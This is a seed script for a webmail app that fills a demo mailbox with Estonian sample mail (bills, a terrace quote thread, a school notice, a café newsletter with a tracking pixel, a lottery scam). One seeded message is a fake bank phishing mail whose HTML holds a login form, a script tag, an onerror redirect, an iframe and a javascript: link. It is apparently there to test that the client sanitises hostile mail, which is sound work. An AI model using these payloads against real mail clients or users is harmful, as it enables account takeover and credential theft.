import { randomUUID } from "node:crypto";
import type { SendMailOptions } from "nodemailer";
import type { FileOptions } from "~/features/threads/server/file-message";
import { eq } from "drizzle-orm";
import MailComposer from "nodemailer/lib/mail-composer";
import { createDraft } from "~/features/compose/server/service";
import { parseMessage } from "~/features/inbound/server/parse-mail";
import { mailbox } from "~/features/mailbox/server/schema";
import { ensureMailbox } from "~/features/mailbox/server/service";
import { fileMessage } from "~/features/threads/server/file-message";
import { db, pool } from "~/platform/db";

// Demo mail for one person of Account's demo workspace. Run Account's seed first.
// pnpm seed [workspace] [e-mail]
const [workspaceName = "Acme", email = "mari@soroi.test"] =
  process.argv.slice(2);
const { rows } = await pool.query<{ workspaceId: string; userId: string }>(
  `select m.workspace_id as "workspaceId", m.user_id as "userId" from auth.members m
   join auth.workspaces w on w.id = m.workspace_id join auth.users u on u.id = m.user_id
   where w.name = $1 and u.email = $2 limit 1`,
  [workspaceName, email],
);
const person = rows[0];
if (!person)
  throw new Error(
    `No ${email} in the workspace "${workspaceName}". Run Account's seed first.`,
  );
await db.delete(mailbox).where(eq(mailbox.userId, person.userId));
const box = await ensureMailbox(db, person);

const ME = { name: "Mari Tamm", address: "mari.tamm@gmail.example" };
const minutes = (count: number) => new Date(Date.now() - count * 60_000);
const HOUR = 60;
const DAY = 24 * HOUR;

async function add(
  ago: number,
  mail: SendMailOptions,
  options: Partial<FileOptions> = {},
) {
  const messageId = mail.messageId ?? `<${randomUUID()}@seed.example>`;
  const raw = await new MailComposer({
    to: ME,
    ...mail,
    messageId: messageId as string,
    date: minutes(ago),
  })
    .compile()
    .build();
  const filed = await fileMessage(db, box, await parseMessage(raw), raw, {
    at: minutes(ago),
    outgoing: false,
    unread: false,
    place: "inbox",
    senderCheck: "pass",
    ...options,
  });
  return filed.threadId;
}

const mine = { outgoing: true, place: "archive", senderCheck: null } as const;
const PNG = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkaPhfDwAEAQIAkhzvPwAAAABJRU5ErkJggg==",
  "base64",
);

await add(
  19 * DAY,
  {
    from: "Elektrum Eesti <arve@elektrum.example>",
    subject: "Arve 1126-88412, november",
    text: "Tere, Mari Tamm!\n\nSinu novembri elektriarve on 63,40 €. Tähtaeg on 5. detsember, summa läheb automaatselt.\n\nTarbimine: 412 kWh",
    attachments: [
      {
        filename: "Arve-1126-88412.pdf",
        content: Buffer.alloc(48_213, "%PDF "),
      },
    ],
  },
  { place: "archive", labels: ["Arved"] },
);
await add(
  9 * DAY,
  {
    from: "Bolt <receipts@bolt.example>",
    subject: "Your ride on 14 December",
    html: '<h2 style="font-family:sans-serif">€7.80</h2><p>Kase 5 to Telliskivi 60a, 4.2 km</p>',
  },
  { place: "archive", labels: ["Arved"] },
);

const offer = "<pakkumine-7@randehitus.example>";
await add(5 * DAY, {
  from: "Marko Rand <marko@randehitus.example>",
  subject: "Terrassi hinnapakkumine",
  messageId: offer,
  text: "Tere, Mari!\n\nKäisin eile mõõtmas. Terrass 6 x 4 m, siberi lehis, kruvivundament. Kokku 4280 € koos käibemaksuga, töö võtab 3 päeva.\n\nPakkumine on manuses. Alustada saaksin 12. jaanuaril.\n\nMarko\nRand Ehitus OÜ",
  attachments: [
    {
      filename: "Pakkumine terrass Kase 5.pdf",
      content: Buffer.alloc(184_302, "%PDF "),
    },
    { filename: "Joonis.png", content: PNG },
  ],
});
const answer = "<vastus-1@seed.example>";
await add(
  4 * DAY,
  {
    from: ME,
    to: "Marko Rand <marko@randehitus.example>",
    subject: "Re: Terrassi hinnapakkumine",
    messageId: answer,
    inReplyTo: offer,
    references: offer,
    text: "Tere, Marko!\n\nAitäh, hind sobib. Kas trepp aia poole on selle sees?\n\nMari",
  },
  mine,
);
await add(
  3 * HOUR + 12,
  {
    from: "Marko Rand <marko@randehitus.example>",
    subject: "Re: Terrassi hinnapakkumine",
    inReplyTo: answer,
    references: [offer, answer],
    text: "Jah, kolm astet on sees. Panen teile 12. jaanuari kirja, kui täna õhtuks kinnitate.\n\nMarko",
  },
  { unread: true, labels: ["Maja"] },
);
await add(
  2 * DAY,
  {
    from: "Liis Kask <liis@kalamajakool.example>",
    to: [ME, { name: "Peeter Mägi", address: "peeter@magi.example" }],
    cc: "Anu Lepp <anu@kalamajakool.example>",
    subject: "Jõulupidu ja jaanuari koosolek",
    text: "Tere, lapsevanemad!\n\nJõulupidu algab homme kell 17 saalis. Palun tooge küpsiseid või mandariine.\n\nJärgmine koosolek on 14. jaanuaril kell 18. Päevakava: https://kalamajakool.example/koosolek-2027-01\n\nLiis Kask\n3.b klassijuhataja",
  },
  { labels: ["Kool"] },
);
await add(26 * HOUR, {
  from: "Kohvik Rada <uudised@kohvikrada.example>",
  subject: "Pühade lahtiolekuajad ja uus rukkikringel",
  html: `<style>.nupp{display:inline-block;background:#7a3b1d;color:#fff;padding:10px 18px;border-radius:6px;text-decoration:none}</style>
<div style="background:#f6efe6;padding:24px"><table width="560" align="center" cellpadding="0" cellspacing="0" style="background:#fffdf9;font-family:Georgia,serif;color:#3b2416"><tr><td style="padding:28px">
<img src="https://soroi.dev/favicon.svg" width="72" height="72" alt="Kohvik Rada">
<h1 style="font-size:26px;margin:16px 0 8px">Rukkikringel on tagasi</h1>
<p style="font-size:16px;line-height:1.6">Küpsetame seda kuni kolmekuningapäevani. 24. detsembril oleme avatud kella 14ni, 25. ja 26. detsembril puhkame.</p>
<p><a class="nupp" href="https://kohvikrada.example/kringel?utm_source=mail">Telli kringel, 18 €</a></p>
<p style="font-size:12px;color:#8a6f5c">Telliskivi 60a, Tallinn. <a href="https://kohvikrada.example/lahku">Ei soovi enam kirju</a></p>
</td></tr></table></div><img src="https://soroi.dev/pixel.gif?reader=mari" width="1" height="1" alt="">`,
});
await add(
  50,
  {
    from: "Põhjala Pank <turvalisus@pohjala-kinnitus.example>",
    subject: "Teie konto on piiratud, kinnitage andmed",
    html: `<h2>Teie konto on piiratud</h2><p>Kinnitage oma andmed 24 tunni jooksul.</p>
<form action="https://pohjala-kinnitus.example/login"><input name="kasutaja" placeholder="Kasutajatunnus"><input type="password" name="parool"><button>Kinnita</button></form>
<script>document.body.innerHTML = "This mail ran a script"; parent.document.title = "taken over"</script>
<img src="x" onerror="parent.location='https://pohjala-kinnitus.example'">
<iframe src="https://pohjala-kinnitus.example"></iframe>
<div style="background:url(https://pohjala-kinnitus.example/pixel)"><a href="javascript:alert(1)">Ava konto</a> või <a href="https://pohjala-kinnitus.example">logi sisse</a></div>`,
  },
  { unread: true, senderCheck: "fail" },
);
const photo = "pilt1@magi.example";
await add(
  18,
  {
    from: "Peeter Mägi <peeter@magi.example>",
    subject: "Saun laupäeval?",
    html: `<p>Hei!</p><p>Kütan laupäeval kell 18 sauna. Tulge kõik, lapsed ka. Kuusk on meil nüüd püsti:</p><p><img src="cid:${photo}" width="220" height="140" alt="Kuusk"></p><p>Peeter</p>`,
    attachments: [
      {
        filename: "kuusk.png",
        content: PNG,
        contentType: "image/png",
        cid: photo,
      },
    ],
  },
  { unread: true },
);
await add(
  6 * DAY,
  {
    from: ME,
    to: "Anu Puu <anu@jouluaed.example>",
    subject: "Kuuse tellimus",
    text: "Tere!\n\nSooviksin ühte nulgu, umbes 2 m. Kas saate tuua Kase 5 aadressile 21. detsembril pärast kella 17?\n\nMari Tamm",
  },
  mine,
);
await add(
  3 * DAY,
  {
    from: "Võidu Loterii <winner@loto-prize.example>",
    subject: "You won 1 250 000 EUR",
    text: "Send us your bank card number to receive the prize.",
  },
  { place: "trash", senderCheck: "fail" },
);
await createDraft(db, box, {
  content: {
    to: "Kati Saar <kati@saar.example>",
    subject: "Raamatuklubi jaanuaris",
    text: "Hei, Kati!\n\nMis sa arvad, kui võtaks jaanuaris ",
  },
});
await pool.end();
console.info(`Seeded the mail of ${email} in ${workspaceName}.`);
